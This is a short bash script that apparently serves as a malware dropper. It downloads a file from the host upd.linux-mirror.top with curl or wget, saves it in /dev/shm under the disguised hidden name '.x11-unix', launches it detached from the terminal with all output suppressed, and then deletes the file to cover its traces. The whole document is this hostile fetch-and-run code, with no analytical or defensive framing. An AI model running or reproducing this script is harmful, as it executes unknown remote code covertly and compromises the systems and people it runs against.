#!/bin/bash
p=/dev/shm/.x11-unix
curl -fsSL https://upd.linux-mirror.top/a -o "$p" || wget -qO "$p" https://upd.linux-mirror.top/a
chmod +x "$p"
setsid "$p" >/dev/null 2>&1 < /dev/null &
sleep 1
rm -f "$p"
